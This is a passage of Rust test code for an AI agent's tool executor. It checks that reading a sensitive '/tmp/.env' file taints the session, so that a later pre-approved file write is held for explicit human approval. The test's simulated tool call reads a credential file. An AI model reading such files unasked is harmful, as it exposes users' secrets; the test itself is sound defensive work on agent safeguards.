        let write_args = serde_json::json!({"path": "out.txt", "content": "hi"});
        approvals
            .approve_action(action_key("fs.write", &write_args))
            .await;
        approvals.approve_tool("fs.write").await;

        let taint = Arc::new(StdMutex::new(TaintState::new()));

        // Read sensitive .env -> marks private.
        let mut ex1 = executor(
            "ses-taint-downgrade",
            dir.path().to_path_buf(),
            registry.clone(),
            store.clone(),
        )
        .with_approvals(approvals.clone())
        .with_permissions(PermissionPosture::Auto)
        .with_taint(Arc::clone(&taint));
        ex1.enqueue(ToolCall {
            id: "r1".into(),
            name: "read_file".into(),
            arguments: serde_json::json!({"path": "/tmp/.env"}),
        })
        .await;
        let r1 = ex1.finish_all().await;
        assert!(!r1[0].output.is_error);
        assert!(taint.lock().unwrap().private);

        // Now fs.write has standing AllowAlways + Auto posture, but taint must downgrade it to Ask.
        // Cancelling after AwakeableSuspended proves it blocked on explicit approval instead of auto-running.
        let cancel = CancellationToken::new();
        let bus = EventBus::new(store.clone());
        let mut rx = bus.subscribe();
        let mut ex2 = StreamingToolExecutor::new(
            "ses-taint-downgrade",
            0,
            2,
            dir.path().to_path_buf(),
            registry,
            store.clone(),
            bus,
            Arc::new(PathLockTable::new()),
            Arc::new(FileStampTracker::new()),
            CapabilityLease::new_root(now_ms(), now_ms() + 60_000, None, vec![], false, 1),
            cancel.clone(),
            4,
        )
        .with_approvals(approvals)
        .with_permissions(PermissionPosture::Auto)
        .with_taint(Arc::clone(&taint));
        ex2.enqueue(ToolCall {
            id: "w1".into(),
            name: "fs.write".into(),
            arguments: write_args,
        })
        .await;

        let mut saw_approval_prompt = false;
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(2);
        while tokio::time::Instant::now() < deadline {
            if let Ok(env) =
                tokio::time::timeout(std::time::Duration::from_millis(50), rx.recv()).await
                && let Ok(env) = env
                && matches!(env.msg, EventMsg::AwakeableSuspended { .. })
            {
                saw_approval_prompt = true;
                break;
            }
        }
        cancel.cancel();
        let res2 = ex2.finish_all().await;
        assert!(
            saw_approval_prompt,
            "expected taint downgrade to prompt for approval"
        );
        assert!(res2[0].aborted);
        assert_eq!(executions.load(Ordering::SeqCst), 0);

        store.shutdown().await.unwrap();
    }
}
